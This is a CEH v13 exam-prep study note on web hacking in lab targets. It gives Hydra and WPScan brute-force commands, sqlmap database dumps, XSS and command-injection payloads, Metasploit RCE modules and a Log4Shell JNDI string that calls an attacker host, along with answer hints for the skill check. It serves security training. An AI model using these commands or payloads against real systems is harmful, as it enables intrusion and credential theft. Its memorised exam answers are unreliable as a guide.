---
tags:
  - CEH-v13
  - skill-check
  - session-hijacking
  - web-server-hacking
  - web-application-hacking
  - SQL-injection
  - XSS
  - command-injection
  - banner-grabbing
  - FTP-brute-force
  - parameter-tampering
  - CMS-identification
  - load-balancer-detection
  - DVWA
  - Hydra
  - sqlmap
  - Burp-Suite
  - WhatWeb
  - practical-lab
aliases:
  - CEH Skill Check Part 3
  - CEH Practical Exam Part 3
date: 2026-06-26
---

# CEH v13 Skill Check — Part III: Web Hacking, Session Hijacking & SQL Injection

> [!note] Scope
> Covers **Modules 11–15**: session hijacking (PCAP), HTTP recon, FTP brute force, banner grabbing, CMS/server identification, load balancer detection, web crawling, parameter tampering, SQL injection, XSS, command injection, and RCE via web app exploitation. Credentials from Skill Check Part 2 (movies.cehorg.com) carry forward here.

---

## Topic Overview

| Topic | Key Tool(s) | Module |
|---|---|---|
| Session Hijacking PCAP Analysis | Wireshark | 11 |
| Clickjacking Vulnerability Test | curl -I (X-Frame-Options check) | 14 |
| HTTP Recon — Server Version | whatweb / curl / nmap | 13 |
| FTP Brute Force + File Retrieval | Hydra + ftp client | 13 |
| Banner Grabbing — ETag | Netcat / Telnet / curl -I | 13 |
| CMS Identification | WhatWeb / WPScan | 13/14 |
| Web App HTTP Server | whatweb / curl / nmap | 13 |
| Web Crawling — PNG Count | HTTrack / Gobuster | 14 |
| Load Balancer Detection | lbd / dig / wafw00f | 13 |
| Web Form Brute Force | Hydra (http-post-form) | 13 |
| Parameter Tampering (IDOR) | Burp Suite / URL manipulation | 14 |
| SQL Injection — User Count | sqlmap | 15 |
| XSS Vulnerability Test | Manual payload / ZAP | 14 |
| DVWA File Access + MD5 Hash Crack | Command injection + hashes.com | 14 |
| Command Injection — User Enumeration | DVWA `net user` | 14 |
| Web App RCE + Flag Extraction | Metasploit / searchsploit / Log4j PoC | 14/15 |

---

## Session Hijacking PCAP Analysis

### Identifying Sniffing/Hijacking Protocol in Wireshark

```
# Open sniffsession.pcap in Wireshark
# Statistics → Protocol Hierarchy → find dominant non-standard protocol

# Key filters:
arp                    # ARP poisoning (most common in CEH session hijacking labs)
tcp                    # TCP session hijacking
icmp                   # ICMP-based attack

# Look for signs of ARP poisoning:
# - Multiple ARP replies from one MAC claiming different IPs
# - Unsolicited ARP replies (gratuitous ARP)
# Wireshark: Preferences → Protocols → ARP/RARP → "Detect ARP request storms"
```

> [!important] Exam Tip
> The answer format **AAA** strongly points to **ARP** (3 uppercase letters). ARP poisoning is the #1 sniffing technique in CEH practical labs — it enables MITM by poisoning the victim's ARP cache with the attacker's MAC.

---

## Clickjacking Vulnerability Test

### What is Clickjacking?
- **Clickjacking** = UI Redressing attack — attacker embeds a target page in a transparent `<iframe>` on a malicious site
- When a victim clicks on the attacker's page, they actually click on the hidden iframe → unwanted actions on the legitimate site
- **Defense:** `X-Frame-Options` header or `Content-Security-Policy: frame-ancestors` header

### Testing for Clickjacking

```bash
# Method 1: curl -I to check for X-Frame-Options
curl -I http://www.goodshopping.com
# If the response LACKS "X-Frame-Options" header → potentially vulnerable

# What a PROTECTED site looks like:
# X-Frame-Options: DENY         ← cannot be framed at all
# X-Frame-Options: SAMEORIGIN   ← can only be framed by same domain
# X-Frame-Options: ALLOW-FROM https://trusted.com  ← allow specific origin

# What a VULNERABLE site looks like:
# [no X-Frame-Options header at all]
```

```bash
# Method 2: Nmap http-headers script
nmap -p 80 --script http-headers www.goodshopping.com
# Look for X-Frame-Options in response headers
```

```html
<!-- Method 3: Manual HTML test — create a test page -->
<html><body>
<iframe src="http://www.goodshopping.com" width="500" height="500"></iframe>
</body></html>
<!-- Open in browser: if page loads inside iframe → vulnerable -->
```

> [!important] Exam Tip
> Answer format **Aaa** = 3 chars = **Yes** (vulnerable) or **No** (not vulnerable). If `X-Frame-Options` header is absent → **Yes** (vulnerable to clickjacking). This is OWASP A05:2021 (Security Misconfiguration).

### Clickjacking vs Other Header Attacks

| Header | Protects Against | Test Method |
|---|---|---|
| `X-Frame-Options` | Clickjacking | Check for absence with `curl -I` |
| `Strict-Transport-Security` | Protocol downgrade | Missing → HTTP allowed |
| `Content-Security-Policy` | XSS + clickjacking | Check for `frame-ancestors` directive |
| `X-Content-Type-Options` | MIME sniffing | Missing → `nosniff` absent |

---

## HTTP Recon — Web Server Version Identification

### Identifying Web Server Version

```bash
# Method 1: WhatWeb (most reliable for CEH)
whatweb -v www.certifiedhacker.com
# Output includes: HTTPServer[nginx/1.XX.X]

# Method 2: curl headers
curl -I https://www.certifiedhacker.com
# Server: nginx/1.XX.X

# Method 3: Nmap with http-headers script
nmap -sV -p 80,443 --script http-headers www.certifiedhacker.com

# Method 4: Nmap banner grab
nmap -sV -p 443 www.certifiedhacker.com
```

> [!note] Nginx Version Format
> Answer format **N.NN.N** = e.g., `1.18.0` or `1.24.0`. The `Server:` response header contains the exact version. Nginx version appears in curl `-I` output as `Server: nginx/1.18.0`.

---

## FTP Brute Force + File Retrieval

### Step 1: Discover the FTP Server

```bash
# Scan CEHORG network for FTP
nmap -p 21 10.10.1.0/24 --open
# Or target known server range
nmap -sV -p 21 [target_IP]
```

### Step 2: Brute Force FTP Credentials with Hydra

```bash
# Using wordlists from EH Workstation-1 Desktop
hydra -L /root/Desktop/username.txt -P /root/Desktop/password.txt ftp://[target_IP] -V -t 4

# Single username if known
hydra -l [username] -P /root/Desktop/password.txt ftp://[target_IP] -V

# Verbose output shows valid credentials:
# [21][ftp] host: 10.10.1.X   login: [user]   password: [pass]
```

### Step 3: Connect and Download flag.txt

```bash
# Connect via FTP
ftp [target_IP]
# Enter username and password when prompted

# FTP commands:
ls                     # list files
get flag.txt           # download flag.txt
bye                    # disconnect

# Read the file locally
cat flag.txt
```

```bash
# Non-interactive FTP (scripted)
ftp -n [target_IP] << 'EOF'
user [username] [password]
binary
get flag.txt
bye
EOF
cat flag.txt
```

> [!important] Hydra FTP Flags
> `-L` = username list file, `-P` = password list file, `-l` = single username, `-p` = single password, `-t 4` = 4 threads (FTP connections may be rate-limited), `-V` = verbose (shows each attempt).

---

## Banner Grabbing — ETag Extraction

### What is an ETag?
- **ETag (Entity Tag)** is an HTTP response header used for cache validation
- Format: `ETag: "hexvalue-size"` or `ETag: "hexvalue"`
- Unique per file version — reveals server-side file system information

### Banner Grabbing Commands

```bash
# Method 1: Netcat (classic CEH method)
nc -vv movies.cehorg.com 80
```
Then type manually:
```
GET / HTTP/1.0
Host: movies.cehorg.com

```
*(Press Enter twice)*

```bash
# Method 2: Telnet
telnet movies.cehorg.com 80
```
Then type:
```
GET / HTTP/1.0
Host: movies.cehorg.com

```

```bash
# Method 3: curl -I (fastest, shows all response headers)
curl -I http://movies.cehorg.com
# Look for: ETag: "3a12345abc6de78-9"

# Method 4: Nmap script
nmap -p 80 --script http-headers movies.cehorg.com
```

> [!note] ETag Format
> Answer format `"NaNNNNNaaaNaaNN*N"` — the ETag includes hex digits and may contain a hyphen, e.g., `"3a12345abc1def23-4"`. The entire value including quotes is the answer.

---

## CMS Identification

### Tools for CMS Detection

```bash
# Method 1: WhatWeb (primary CEH tool)
whatweb -v www.cehorg.com
# Output: WordPress[5.X.X], or Joomla, Drupal, etc.

# Method 2: WPScan (WordPress-specific)
wpscan --url http://www.cehorg.com
# Confirms if WordPress; enumerates plugins/themes/users

# Method 3: Nmap http-enum
nmap --script http-enum www.cehorg.com
# /wp-login.php found = WordPress
# /administrator/ found = Joomla

# Method 4: Manual URL checks
curl http://www.cehorg.com/wp-login.php    # WordPress login page
curl http://www.cehorg.com/administrator/  # Joomla admin
curl http://www.cehorg.com/user/login      # Drupal login
```

**CMS Fingerprints:**

| CMS | Indicator | URL Pattern |
|---|---|---|
| **WordPress** | `wp-content/`, `wp-login.php`, `wp-includes/` | `/wp-login.php` |
| **Joomla** | `Joomla!` in meta, `/administrator/` | `/administrator/index.php` |
| **Drupal** | `Drupal.settings`, `drupal.js` | `/user/login` |
| **Magento** | `Mage.Cookies`, skin/frontend | `/admin` |

> [!important] Exam Tip
> Format **AaaaAaaaa** = 9 chars, capital 1st and 5th = **WordPress** (W-o-r-d-P-r-e-s-s). WhatWeb is the fastest confirmation tool. Look for `wp-login.php` in gobuster output or `/wp-content/` in page source.

### WPScan — WordPress User Brute Force

Once WordPress is confirmed, WPScan can brute-force user credentials directly (bypasses the need for Hydra http-post-form):

```bash
# Brute-force a specific user
wpscan --url http://www.cehorg.com/ -U adam -P /home/attacker/Desktop/Wordlist/password.txt

# Enumerate users first (if username unknown)
wpscan --url http://www.cehorg.com/ --enumerate u

# Full enum + brute force
wpscan --url http://www.cehorg.com/ --enumerate u,p,t --passwords /path/to/wordlist.txt
```

**WPScan Flag Reference:**

| Flag | Meaning |
|---|---|
| `--url` | Target WordPress URL |
| `-U` / `--usernames` | Username or file with usernames |
| `-P` / `--passwords` | Password wordlist file |
| `--enumerate u` | Enumerate usernames |
| `--enumerate p` | Enumerate plugins |
| `--enumerate t` | Enumerate themes |
| `--api-token` | WPScan API token (for vuln DB lookup) |

> [!important] WPScan vs Hydra for WordPress
> Use **WPScan** when the target is confirmed WordPress — it handles WordPress-specific login logic, XML-RPC, and nonce tokens automatically. Use **Hydra http-post-form** for non-WordPress web forms.

---

## Web App HTTP Server Identification

### Identifying the HTTP Server

```bash
# curl -I shows the Server header
curl -I http://movies.cehorg.com
# Server: Microsoft-IIS/10.0
# or: Apache/2.4.51 (Unix)
# or: nginx/1.18.0

# WhatWeb
whatweb movies.cehorg.com

# Nmap service version detection
nmap -sV -p 80 movies.cehorg.com
```

> [!note] Server Header Format
> Answer format **Aaaaaaaaa-AAA/NN.N** = 9 + dash + 3 + slash + version. This matches **Microsoft-IIS/10.0**:
> - Microsoft = 9 chars (M-i-c-r-o-s-o-f-t)
> - IIS = 3 chars (uppercase)
> - 10.0 = version format NN.N

---

## Web Crawling — File Enumeration

### Tools for Web Crawling

```bash
# Method 1: Gobuster directory scan with PNG extension filter
gobuster dir -u http://movies.cehorg.com/images/ \
  -w /usr/share/wordlists/dirb/common.txt \
  -x png \
  -t 20

# Method 2: dirb
dirb http://movies.cehorg.com/images/ -X .png

# Method 3: wget recursive (download and count)
wget -r -l 2 --accept=png -P /tmp/crawl/ http://movies.cehorg.com/images/
find /tmp/crawl/ -name "*.png" | wc -l

# Method 4: HTTrack (full site mirror)
httrack http://movies.cehorg.com -O /tmp/httrack/
find /tmp/httrack/ -path "*/images/*.png" | wc -l

# Method 5: curl + grep from directory listing (if directory listing enabled)
curl http://movies.cehorg.com/images/ | grep -o 'href="[^"]*\.png"' | wc -l
```

> [!note] Content Gap
> The actual PNG count depends on the lab environment. The format **N** = single digit, meaning 1–9 PNG files. Check if directory listing is enabled at `http://movies.cehorg.com/images/` — if so, you can count directly from the HTML index.

---

## Load Balancer Detection

### Load Balancer Detection Tools

```bash
# Method 1: lbd (Load Balancer Detector) — primary CEH tool
lbd eccouncil.org
# Output: "eccouncil.org does have a load-balancer."
# Shows the detected LB type

# Method 2: dig — multiple A records = load balanced
dig eccouncil.org
# Multiple IPs = DNS-based load balancing

# Method 3: wafw00f — detects WAF (often co-located with LB)
wafw00f eccouncil.org

# Method 4: nmap
nmap -sV eccouncil.org

# Method 5: Online tools
# https://check-host.net/check-dns?host=eccouncil.org
```

> [!important] Exam Tip
> Format **aaaaaaaaaa** = 10 lowercase letters. **Cloudflare** is exactly 10 characters (c-l-o-u-d-f-l-a-r-e). EC-Council websites commonly use Cloudflare as their CDN/load balancer. `lbd eccouncil.org` will confirm this.

### lbd Output Interpretation

```
# lbd detects two types of load balancing:
# 1. DNS-based: different IPs returned on repeated queries
# 2. HTTP-based: different server headers/IDs in repeated requests

lbd eccouncil.org
# Expected output includes the technology name (cloudflare, nginx, haproxy, etc.)
```

---

## Web Form Brute Force

### Step 1: Identify the Login Form Parameters

```bash
# Open www.cehorg.com in browser
# Attempt login → capture the POST request in Burp Suite
# Note: form action URL, field names (username, password), failure message

# Burp Suite → Proxy → Intercept → login attempt
# POST /login HTTP/1.1
# username=test&password=test
# Response contains: "Invalid credentials" or similar failure string
```

### Step 2: Hydra Web Form Brute Force

```bash
# Syntax for HTTP POST form
hydra -l adam -P /root/Desktop/password.txt \
  www.cehorg.com \
  http-post-form "/login:username=^USER^&password=^PASS^:Invalid" \
  -V -t 10

# Breakdown:
# /login           = the login page path (adjust to actual URL)
# username=^USER^  = username field name with placeholder
# password=^PASS^  = password field name with placeholder
# :Invalid         = failure string (substring of error message)
```

```bash
# If the login uses a different path or method:
# For HTTPS:
hydra -l adam -P /root/Desktop/password.txt \
  -s 443 -S \
  www.cehorg.com \
  https-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials" \
  -V

# If GET-based login:
hydra -l adam -P /root/Desktop/password.txt \
  www.cehorg.com \
  http-get-form "/login?user=^USER^&pass=^PASS^:Login failed" \
  -V
```

> [!important] Hydra http-post-form Syntax
> Three colon-separated fields inside the quotes: `"PATH:POST_DATA:FAILURE_STRING"`
> - `^USER^` = username placeholder (replaced by Hydra)
> - `^PASS^` = password placeholder (replaced by Hydra)
> - Failure string = any substring of the failed-login page response (NOT the success page)
>
> Answer format **aaaaaaNNNN** = 6 lowercase letters + 4 digits, e.g., `qwerty1234` or `soccer2023`.

---

## Parameter Tampering (IDOR)

### What is Parameter Tampering?
- Modifying URL query parameters or POST body values to access unauthorized data
- Classic IDOR (Insecure Direct Object Reference) vulnerability
- CEH maps this to **OWASP A01:2021 — Broken Access Control**

### Method 1: Direct URL Manipulation

```
# Find a user profile or data page with an ID parameter, e.g.:
http://movies.cehorg.com/user?id=1
http://movies.cehorg.com/profile.php?id=1
http://movies.cehorg.com/account?user_id=1

# Change the ID to 1003:
http://movies.cehorg.com/user?id=1003
```

### Method 2: Burp Suite Intercept

```
1. Open Burp Suite → Proxy → Intercept: ON
2. Navigate to a user profile page (e.g., your own profile at ID 1001 or 1002)
3. Intercept the GET/POST request
4. Change id=1001 → id=1003
5. Forward the modified request
6. Page response shows the user for ID 1003
```

### Method 3: Burp Repeater

```
1. Send a user profile request to Repeater (Ctrl+R)
2. Modify the id parameter in the Request panel
3. Click Send → read Username/DisplayName in Response panel
```

> [!note] Answer Format
> **Aaaaa** = 5 chars, first capitalized = a name like "James", "Jones", or "Admin". Use the ID 1003 to enumerate the user.

---

## SQL Injection — Database User Enumeration

### Pre-condition
- Login to movies.cehorg.com with credentials: **Jason / welcome**
- Extract the session cookie for sqlmap

### Step 1: Extract Session Cookie

```javascript
// In browser → Developer Tools (F12) → Console:
document.cookie
// Copy the entire cookie string
```

### Step 2: SQLi with sqlmap

```bash
# Identify injectable parameter first (search box, ID param, etc.)
# Example URL: http://movies.cehorg.com/search?query=test

# Step 1: Enumerate databases
sqlmap -u "http://movies.cehorg.com/search?query=1" \
  --cookie="[paste_cookie_here]" \
  --dbs \
  --batch

# Step 2: Enumerate tables in the identified database
sqlmap -u "http://movies.cehorg.com/search?query=1" \
  --cookie="[cookie]" \
  -D [database_name] \
  --tables \
  --batch

# Step 3: Dump the users table
sqlmap -u "http://movies.cehorg.com/search?query=1" \
  --cookie="[cookie]" \
  -D [database_name] \
  -T users \
  --dump \
  --batch

# Step 4: Count users
# Either: count rows in the dumped output
# Or: use --count flag
sqlmap -u "http://movies.cehorg.com/search?query=1" \
  --cookie="[cookie]" \
  -D [database_name] \
  -T users \
  --count \
  --batch
```

### If Session-Based (POST form)

```bash
# Capture the POST login request, then:
sqlmap -u "http://movies.cehorg.com/login" \
  --data="username=Jason&password=welcome" \
  --dbs \
  --batch

# For cookie-authenticated POST:
sqlmap -u "http://movies.cehorg.com/movies?id=1" \
  --cookie="session=[token]; PHPSESSID=[id]" \
  --dbs --batch
```

> [!important] sqlmap Full Chain
> `--dbs` → identify database → `-D db --tables` → find users table → `-D db -T users --dump` → count rows in output. Answer format **N** = single digit = 1–9 users total in the database.

---

## XSS Vulnerability Testing

### Manual XSS Payloads

```html
<!-- Basic alert test — inject into search box, comment field, profile name -->
<script>alert('XSS')</script>

<!-- If script tags are filtered: -->
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
<iframe src="javascript:alert('XSS')">

<!-- URL-encoded variant -->
%3Cscript%3Ealert('XSS')%3C%2Fscript%3E
```

### OWASP ZAP Automated XSS Scan

```bash
# Launch ZAP
owasp-zap &

# Steps:
# 1. URL: http://www.cehorg.com → Spider
# 2. Active Scan → run
# 3. Alerts tab → look for "Cross Site Scripting (Reflected)" or "Cross Site Scripting (Stored)"
# ZAP color: Orange = Medium, Red = High
```

```bash
# ZAP CLI (headless)
zap-cli start
zap-cli open-url http://www.cehorg.com
zap-cli spider http://www.cehorg.com
zap-cli active-scan http://www.cehorg.com
zap-cli alerts | grep -i xss
```

> [!important] Exam Tip
> Answer format **Aa** = 2 characters. **"No"** = No + 2 chars. But "Yes" = 3 chars. Format `Aa` = capital first + lowercase second = **"No"** (2 chars). However, if the application IS vulnerable, the answer would be "Yes" (3 chars, format Aaa). Always test first and let the XSS popup confirm.

### XSS Types

| Type | Stored | Impact |
|---|---|---|
| **Reflected XSS** | No — payload in URL/request | Session theft via crafted link |
| **Stored XSS** | Yes — in database | Affects all users viewing the page |
| **DOM XSS** | No — client-side JS | Browser-side manipulation |

---

## DVWA — File Access & MD5 Hash Cracking

### Step 1: Access the DVWA System

```
# DVWA URL: http://10.10.10.25:8080/DVWA
# Login: admin / password
# Navigate to: Command Injection module (Security: Low)
```

### Step 2: Read the Hash File via Command Injection

```cmd
# In DVWA Command Injection field, use:
127.0.0.1 && type C:\wamp64\www\DVWA\hackable\uploads\Hash.txt

# Or pipe the command:
127.0.0.1 | type C:\wamp64\www\DVWA\hackable\uploads\Hash.txt

# The MD5 hash will be displayed, e.g.:
# 5f4dcc3b5aa765d61d8327deb882cf99
```

### Step 3: Crack the MD5 Hash

```
# Online: https://hashes.com/en/decrypt/hash
# Paste the MD5 hash → click Decrypt
# Returns the original plaintext

# Or using John the Ripper:
echo "5f4dcc3b5aa765d61d8327deb882cf99" > hash.txt
john --format=raw-md5 hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

# Or Hashcat:
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

> [!note] MD5 Answer Format
> **Aa*aaNa** = mixed case + asterisk + digits, e.g., `It*is1a` or `Ec*ho1a`. The asterisk in the format means a literal `*` character in the cracked plaintext.

---

## Command Injection — User Account Enumeration

### DVWA Command Injection Methodology

```
# Security Level: Low (default in CEH labs)
# Navigate: DVWA → Command Injection
```

**Windows (DVWA on Windows with wamp64):**
```cmd
# Count all user accounts:
127.0.0.1 && net user
# Lists all local user accounts

# Count non-admin/non-Guest:
# Manually count from net user output, exclude "Admin" and "Guest"
```

**Linux (if on Linux target):**
```bash
127.0.0.1 && cat /etc/passwd | grep -v "nologin\|false" | wc -l
# Or:
127.0.0.1 && getent passwd | awk -F: '$3>=1000 {print $1}'
# Lists human users (UID >= 1000)
```

### Common DVWA Command Injection Operators

| Operator | Behavior | Example |
|---|---|---|
| `&&` | Run second if first succeeds | `127.0.0.1 && net user` |
| `\|\|` | Run second if first fails | `x \|\| net user` |
| `\|` | Pipe (always runs second) | `127.0.0.1 \| whoami` |
| `;` | Linux: always run both | `127.0.0.1; id` |
| `&` | Background + run second | `127.0.0.1 & net user` |

> [!note] Excluding Admin and Guest
> The question says "Exclude admin/Guest". On `net user` output, manually count all accounts shown EXCEPT Administrator and Guest. Typical answer **N** = single digit, usually 1–5 additional accounts.

---

## Web Application RCE — Flag Extraction

### Step 1: Identify the Vulnerable Web App on Port 8080

```bash
# Service version detection
nmap -sV -p 8080 [target_Linux_IP]
# Example outputs:
# Apache Tomcat 9.0.XX
# Jenkins 2.XXX
# Werkzeug 1.0.X (Python/Flask)
# Glassfish 5.X

# Get HTTP banner
curl -I http://[target_IP]:8080/
whatweb http://[target_IP]:8080/
```

### Log4Shell (CVE-2021-44228) — Java/Log4j RCE

**Log4Shell** is one of the most critical RCE vulnerabilities. It affects **Apache Log4j 2.x** (versions < 2.15.0), a logging library used in millions of Java applications.

**Discovery:** Use **OpenVAS** or Nmap scripts — OpenVAS scan will flag `Apache Log4j RCE (Log4Shell)` as a Critical finding.

```bash
# Identify Log4j via OpenVAS scan result:
# Title: "Apache Log4j 2.x RCE (Log4Shell) — CVE-2021-44228"
# CVSS: 10.0 Critical

# Python PoC exploit (from ExploitDB or GitHub):
# Note: Requires Java + JNDI server running on attacker machine
python3 log4j_poc.py --target http://[target_IP]:8080/ --lhost [attacker_IP] --lport 9001

# Verify: if you get a callback on your JNDI listener → vulnerable
```

**Attack Chain Summary:**
1. Attacker sends `${jndi:ldap://[attacker]:1389/exploit}` in any logged field (URL, User-Agent, username)
2. Vulnerable Log4j resolves the JNDI lookup
3. Contacts attacker's LDAP/RMI server
4. Downloads and executes attacker's malicious Java class → RCE

> [!warning] PoC Dependency
> The Python PoC for Log4Shell requires a Java runtime on the attacker machine to serve the JNDI payload. If PoC fails, check: (1) Java is installed, (2) JNDI listener port is open, (3) target can reach attacker IP.

### Step 2: Find the Exploit

```bash
# Search for known exploits
searchsploit [service_name] [version]
# e.g., searchsploit apache tomcat 9.0
# e.g., searchsploit log4j

# Or use Metasploit search
msfconsole -q
msf> search type:exploit name:[service]
msf> search cve:2021-44228
```

### Step 3: Exploit via Metasploit

```bash
msfconsole -q

# Common web app exploits at port 8080:
# Apache Struts RCE:
use exploit/multi/http/struts2_content_type_ognl
set RHOSTS [target_IP]
set RPORT 8080
set TARGETURI /struts2-showcase/
run

# Apache Tomcat Manager Upload:
use exploit/multi/http/tomcat_mgr_upload
set RHOSTS [target_IP]
set RPORT 8080
set HttpUsername [user]
set HttpPassword [pass]
run

# Jenkins Script Console RCE:
use exploit/multi/http/jenkins_script_console
set RHOSTS [target_IP]
set RPORT 8080
run

# Werkzeug Debug Console RCE:
use exploit/multi/http/werkzeug_debug_rce
set RHOSTS [target_IP]
set RPORT 8080
run
```

### Step 4: Find and Read RootFlag.txt

```bash
# Once meterpreter/shell obtained:

# Meterpreter:
meterpreter > search -f RootFlag.txt
meterpreter > cat /path/to/RootFlag.txt

# Linux shell:
find / -name "RootFlag.txt" 2>/dev/null
cat /path/to/RootFlag.txt

# Common locations:
cat /root/RootFlag.txt
cat /home/root/RootFlag.txt
cat /var/www/RootFlag.txt
cat /opt/RootFlag.txt
```

> [!note] RootFlag Format
> **Aa*aaNNNN** = mixed caps + asterisk + 4 digits, e.g., `Ec*il2024`. This is a capture-the-flag style flag — read the file content exactly as shown.

---

## Wireshark Quick Reference — Session Hijacking Detection

```
# ARP poisoning indicators:
arp                              # Show all ARP traffic
# Look for: multiple ARP replies from one MAC claiming different IPs

# TCP session hijacking:
tcp.flags.syn == 1 && tcp.flags.ack == 0    # SYN flood
tcp.seq != tcp.nxtseq                        # Out-of-sequence packets

# HTTP session hijacking (credential theft):
http.request.method == "POST"
http.cookie                                  # Session cookie visibility
```

---

## Complete Tool Summary for Part 3

### Web Recon Toolkit

```bash
# HTTP headers / server version
curl -I http://[target]
whatweb -v [target]
nmap -sV -p 80,443,8080 [target]

# CMS detection
whatweb [target]
wpscan --url [target]
nmap --script http-enum [target]

# Load balancer detection
lbd [target]
dig [target]                  # Multiple A records = LB
wafw00f [target]              # WAF detection (often co-located)

# Directory/file enumeration
gobuster dir -u http://[target] -w [wordlist] -x png,php,html
dirb http://[target]
```

### Exploitation Toolkit

```bash
# FTP brute force
hydra -L users.txt -P pass.txt ftp://[target] -V -t 4

# Web form brute force
hydra -l [user] -P pass.txt [host] http-post-form "/login:user=^USER^&pass=^PASS^:fail_msg" -V

# SQL injection
sqlmap -u "http://[target]/page?id=1" --cookie="[cookie]" --dbs --batch
sqlmap -u "..." -D [db] -T users --dump --batch

# Command injection (DVWA operators)
127.0.0.1 && [command]        # Windows
127.0.0.1; [command]          # Linux

# XSS test payload
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
```

---

## Exam Cheatsheet

### Challenge Format Hints → Expected Answers

| Format | Characters | Likely Answer |
|---|---|---|
| `AAA` | 3 uppercase | `ARP` (sniffing protocol) |
| `N.NN.N` | version | `1.18.0` (Nginx version) |
| `AaaaAaaaa` | 9 chars, caps 1+5 | `WordPress` (CMS) |
| `Aaaaaaaaa-AAA/NN.N` | server header | `Microsoft-IIS/10.0` |
| `aaaaaaaaaa` | 10 lowercase | `cloudflare` (load balancer) |
| `aaaaaaNNNN` | 6 lower + 4 digits | brute-forced password |
| `Aaaaa` | 5 chars, 1 cap | username like `James` |
| `N` | single digit | count (1–9) |
| `Aa` | 2 chars | `No` (XSS not vulnerable) |

### Key Tool Commands

| Task | Command |
|---|---|
| Web server version | `curl -I http://[target]` |
| CMS identification | `whatweb -v [target]` |
| Load balancer | `lbd [domain]` |
| FTP brute force | `hydra -L users.txt -P pass.txt ftp://[target]` |
| Web form brute force | `hydra -l user -P pass.txt host http-post-form "path:fields:fail"` |
| ETag via banner grab | `nc -vv [host] 80` → `GET / HTTP/1.0` → read ETag |
| SQL injection | `sqlmap -u "url?id=1" --cookie="[c]" --dbs --batch` |
| User count in DB | `sqlmap ... -T users --count` |
| Command injection | `127.0.0.1 && net user` (Windows DVWA) |
| MD5 crack online | https://hashes.com/en/decrypt/hash |
| Find flag file | `find / -name "RootFlag.txt" 2>/dev/null` |
| Clickjacking test | `curl -I http://[target]` → absence of `X-Frame-Options` header = vulnerable |
| WPScan brute force | `wpscan --url http://[target]/ -U [user] -P /path/to/wordlist.txt` |
| Log4j detection | OpenVAS scan → "Apache Log4j 2.x RCE (Log4Shell) CVE-2021-44228" = Critical |

### Critical Distinctions

| Concept | Key Point |
|---|---|
| Reflected XSS | Payload in URL, not stored — affects only the clicking user |
| Stored XSS | Payload saved in DB — affects all visitors |
| IDOR vs CSRF | IDOR = object access; CSRF = forced action as victim |
| Parameter tampering | Change URL/POST params to access other users' data (IDOR) |
| Hydra `^USER^` / `^PASS^` | Exact placeholder syntax — case sensitive |
| sqlmap `--batch` | Auto-accepts all prompts — required for non-interactive use |
| DVWA Security Low | Required for command injection to work without filter bypass |
| ETag header | Contains file hash + size; reveals inode info on Apache (information disclosure) |
| `lbd` tool | Detects DNS-based AND HTTP-based load balancing; shows provider name |
| WhatWeb vs WPScan | WhatWeb = general tech stack; WPScan = WordPress-specific deep scan |
| Clickjacking = absent header | Missing `X-Frame-Options` → page can be embedded in iframe → Yes vulnerable |
| WPScan `-U`/`-P` flags | `-U` = username (or file); `-P` = password wordlist; built-in WordPress brute force |
| Log4Shell trigger | `${jndi:ldap://attacker/x}` in any logged field → JNDI lookup → Java class execution |
| CVE-2021-44228 | Apache Log4j 2.x < 2.15.0; CVSS 10.0; Java JNDI LDAP/RMI injection → RCE |
